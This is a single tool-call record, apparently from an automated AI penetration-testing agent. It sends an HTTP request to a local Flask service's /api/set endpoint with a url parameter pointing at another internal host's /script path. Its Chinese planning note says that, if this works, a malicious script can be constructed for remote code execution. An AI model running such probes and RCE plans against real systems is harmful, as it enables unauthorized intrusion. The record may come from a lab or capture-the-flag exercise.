# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s；若 32872 存在 /api/set 且随后 /script 随之变化，则 flask_api 自持存储为脚本源，构造恶意脚本即可 RCE","directly_call_identifier":"probe_flask_api_own_api_set","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"url=http://172.17.0.1:9091/script","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32872/api/set"},"next_movements":[{"content":"探测 flask_api 自身的 /api/set 存储端点，验证 /script 是否随其存储 url 变化","id":"probe_flask_api_params","op":"doing"}],"server_name":""}
```

